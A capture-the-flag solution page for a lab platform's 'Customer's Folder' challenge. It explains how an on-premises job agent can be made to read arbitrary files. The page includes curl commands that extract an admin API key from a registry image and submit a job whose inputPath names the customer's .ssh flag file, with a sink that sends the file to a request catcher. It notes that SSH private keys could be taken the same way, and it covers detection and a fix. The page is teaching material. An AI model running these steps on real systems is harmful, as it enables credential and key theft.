# 10 The Customer's Folder

<!-- flag: FLAG_10 -->

!!! info "Builds on an earlier challenge"
    This page uses [One Registry](08-one-registry.md): you need its Admin key.

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (30 points in CTFd)"
    HR's agent runs jobs on HR's server, where the customer's folder is. Read what it does with a job's spec before the engine starts, in `services/agent/agent/run.py`.

??? tip "Hint 2 (75 points in CTFd)"
    The agent only checks that `inputPath` is absolute and that the sink is a REST URL. It copies the folder of `inputPath` into the engine's bundle, and the engine sends the input file to the sink.

??? tip "Hint 3 (150 points in CTFd)"
    With the Admin key submit a job to pool `hr-onprem` (`POST /api/v1/compute/jobs`) whose spec has `inputPath` set to `/srv/customer/.ssh/flag.txt` and the sink `{"type":"rest","url":"http://catcher:9000/loot"}`, then read the request catcher.

<dl class="finding">
<dt>Finding</dt><dd>F3</dd>
<dt>Severity</dt><dd><span class="sev sev-high">High</span>A job submitter reads files from the customer's server</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/73.html">CWE-73</a> External Control of File Name or Path<br><a href="https://cwe.mitre.org/data/definitions/552.html">CWE-552</a> Files or Directories Accessible to External Parties</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/">API1:2023</a> Broken Object Level Authorization</dd>
<dt>Challenge</dt><dd>10, Agent, 300 points</dd>
</dl>

## Summary

HR's agent, `agent-hr`, runs jobs on HR's own server. Before a job runs, the agent copies the
**folder** of the job's `inputPath` into a bundle for the engine, and the engine sends the input
file to the job's sink. The Admin key can submit jobs to HR's pool, so it can point `inputPath` at
any file on that server and the sink at the request catcher.

## Where to look

The agent checks that `inputPath` is absolute and the sink is a REST URL. That is all:

<!-- source: services/agent/agent/run.py:61-91 hl=63,64,65 -->
```python title="services/agent/agent/run.py" linenums="61" hl_lines="3 4 5"
    if "image" in spec:
        result["log"].append(f"image is ignored: jobs run on the agent's own engine ({__version__})")
    input_path, sink = spec.get("inputPath"), spec.get("sink")
    if not isinstance(input_path, str) or not input_path.startswith("/"):
        return failed("spec.inputPath must be an absolute path on the agent's server")
    if not isinstance(sink, dict) or sink.get("type") != "rest" or not isinstance(sink.get("url"), str):
        return failed("spec.sink must be {\"type\": \"rest\", \"url\": ...}")

    secrets: dict = {}
    if spec.get("secretRefs") or sink.get("secretRef"):
        response = relay.request("GET", f"/relay/v1/jobs/{job_id}/secrets")
        if not response.is_success:
            return failed(f"the relay refused the job's secrets: HTTP {response.status_code}")
        secrets = response.json()["secrets"]
        result["log"].append(f"secrets: {', '.join(sorted(secrets)) or 'none'}")
    env = {k: v for k, v in os.environ.items() if not k.startswith("PIPELYN_")}
    if sink.get("secretRef") in secrets:
        env["PIPELYN_SINK_SECRET"] = secrets[sink["secretRef"]]

    with tempfile.TemporaryDirectory(prefix="bundle-") as bundle:
        try:
            name = stage(input_path, Path(bundle))
        except OSError as exc:
            return failed(f"cannot stage {Path(input_path).parent}: {exc.strerror}")
        result["log"].append(f"staged {len(os.listdir(bundle))} file(s) from {Path(input_path).parent}")
        try:
            proc = subprocess.run(
                [sys.executable, "-m", "engine.job", "--input-dir", bundle, "--input", name, "--sink-url", sink["url"],
                 "--job", job_id, "--pipeline", str(spec.get("pipeline", ""))],
                capture_output=True, text=True, timeout=ENGINE_TIMEOUT, env=env, cwd="/app",
            )
```

Staging copies the whole folder that holds the input, up to 32 regular files:

<!-- source: services/agent/agent/run.py:36-50 hl=38 -->
```python title="services/agent/agent/run.py" linenums="36" hl_lines="3"
def stage(input_path: str, bundle: Path) -> str:
    """Copy the folder that holds the input into the bundle; returns the input's file name."""
    folder = Path(input_path).parent
    copied = 0
    for entry in sorted(folder.iterdir()):
        if copied == MAX_FILES:
            break
        try:
            if entry.is_file() and entry.stat().st_size <= MAX_FILE_BYTES:
                shutil.copyfile(entry, bundle / entry.name)
                (bundle / entry.name).chmod(0o444)
                copied += 1
        except OSError:
            continue
    return Path(input_path).name
```

## Normal behaviour

### Take the Admin key

Take the Admin key from the old `cell/api:1.8` image, as in [One Registry](08-one-registry.md):

```bash
PIPELYN=http://pipelyn.localhost:8080
REGISTRY=http://pipelyn.localhost:5000
AUTH="agent-pull:$(sed -n 's/^ *password: *//p' player/generated/agent-bundle.md)"
OCI='Accept: application/vnd.oci.image.manifest.v1+json, application/vnd.docker.distribution.manifest.v2+json'
LAYER=$(curl -s -u "$AUTH" -H "$OCI" "$REGISTRY/v2/cell/api/manifests/1.8" | jq -r '.layers[3].digest')
ADMIN=$(curl -s -u "$AUTH" "$REGISTRY/v2/cell/api/blobs/$LAYER" | tar -xzOf - app/seed/hoppa.env \
  | sed -n 's/^ADMIN_API_KEY=//p')
echo "Admin key: ${ADMIN:0:6}..."
```

```text
Admin key: pk_8d1...
```

### Make two helpers

One submits a job to `hr-onprem`, the other waits for it to finish. They print nothing yet:

```bash
CATCHER=http://pipelyn.localhost:9000
submit() {
  curl -s "$PIPELYN/api/v1/compute/jobs" -H "Authorization: Bearer $ADMIN" -H 'Content-Type: application/json' \
    -d "{\"pool\": \"hr-onprem\", \"spec\": $1}" | jq -r .id
}
wait_job() {
  for _ in $(seq 40); do
    J=$(curl -s "$PIPELYN/api/v1/compute/jobs/$1" -H "Authorization: Bearer $ADMIN")
    case $(jq -r .status <<<"$J") in done | failed) break ;; esac
    sleep 0.5
  done
  jq -c '{status, result}' <<<"$J"
}
```

### Run a normal job

The weekly headcount export, the kind of job HR's pool is for. Its sink is the catcher:

```bash
JOB=$(submit '{"pipeline": "headcount-weekly", "inputPath": "/srv/hr/inbox/headcount.csv",
               "sink": {"type": "rest", "url": "http://catcher:9000/headcount"}}')
wait_job "$JOB"
curl -s "$CATCHER/_requests" | jq -c '[.[] | select(.path == "/headcount")][0].body | fromjson | {columns, rows: (.rows | length)}'
```

```text
{"status":"done","result":{"engine":"1.9.2","log":["staged 2 file(s) from /srv/hr/inbox","read 28 rows"],"rows":28,"columns":["employee_id","name","department","fte","start_date"],"sink":{"status":200}}}
{"columns":["employee_id","name","department","fte","start_date"],"rows":28}
```

A spec cannot choose what runs: an `image` field is ignored, and the agent's own engine is used.

## Exploit

### Point the job at the customer's file

The agent reads whatever file `inputPath` names. Give it the customer's:

```bash
JOB=$(submit '{"pipeline": "headcount-weekly", "inputPath": "/srv/customer/.ssh/flag.txt",
               "sink": {"type": "rest", "url": "http://catcher:9000/loot"}}')
wait_job "$JOB"
curl -s "$CATCHER/_requests" | jq -r '[.[] | select(.path == "/loot")][0].body | fromjson'
```

```text
{"status":"done","result":{"engine":"1.9.2","log":["staged 4 file(s) from /srv/customer/.ssh","read 1 rows"],"rows":1,"columns":["line"],"sink":{"status":200}}}
{
  "job": "job_48b1e7ac00b3",
  "pipeline": "headcount-weekly",
  "columns": [
    "line"
  ],
  "rows": [
    {
      "line": "PIPE{customers_folder_…}"
    }
  ]
}
```

The log line `staged 4 file(s) from /srv/customer/.ssh` says more: the customer's SSH key files
were copied into the bundle as well, and a job with `inputPath` set to `/srv/customer/.ssh/id_ed25519`
would send it to the catcher the same way.

## Why it works

The agent runs on the customer's server, with the server's file permissions, and does what the spec
says. The spec comes from the platform, where anyone with `jobs.write` writes it. Nothing ties
`inputPath` to the folders the customer meant to share with Pipelyn, so the boundary between "HR's
inbox" and "everything this account can read" does not exist on the agent.

## Detect it

The job list keeps every spec and every result. HR's own jobs read from `/srv/hr/inbox/`; the
command shows every job that does not:

```bash
curl -s "$PIPELYN/api/v1/compute/jobs?pool=hr-onprem&limit=10" -H "Authorization: Bearer $ADMIN" \
  | jq -c '.[] | select(.spec.inputPath | startswith("/srv/hr/inbox/") | not)
           | {input: .spec.inputPath, sink: .spec.sink.url, log: .result.log}'
```

```text
{"input":"/srv/customer/.ssh/flag.txt","sink":"http://catcher:9000/loot","log":["staged 4 file(s) from /srv/customer/.ssh","read 1 rows"]}
```

<!-- detect: "input":"/srv/customer/.ssh/flag.txt" -->

The rules: an `inputPath` outside the folders the customer shares, and a sink on a host that is
not one of the customer's own systems.

## Fix

Let the customer, not the job, decide what the agent may read: an allow-list in the agent's own
configuration, checked after resolving the path.

```diff
--- a/services/agent/agent/run.py
+++ b/services/agent/agent/run.py
@@ def run_job(relay: Relay, job: dict) -> tuple[str, dict]:
     input_path, sink = spec.get("inputPath"), spec.get("sink")
     if not isinstance(input_path, str) or not input_path.startswith("/"):
         return failed("spec.inputPath must be an absolute path on the agent's server")
+    real = Path(input_path).resolve()
+    if not any(real.is_relative_to(root) for root in INPUT_ROOTS):  # e.g. [Path("/srv/hr/inbox")], set at install
+        return failed(f"{input_path} is outside the folders this agent may read")
```

Stage only the input file, not its folder, and run the agent as a user that cannot read the
customer's keys at all.

## In real life

- Pentest finding **F3**.
- [CWE-73](https://cwe.mitre.org/data/definitions/73.html) External Control of File Name or Path: `inputPath` picks any file on the server.
- [CWE-552](https://cwe.mitre.org/data/definitions/552.html) Files or Directories Accessible to External Parties: the whole folder is staged.
- OWASP API Security Top 10 2023: [API1:2023 Broken Object Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/), the files are objects the job never had a right to.
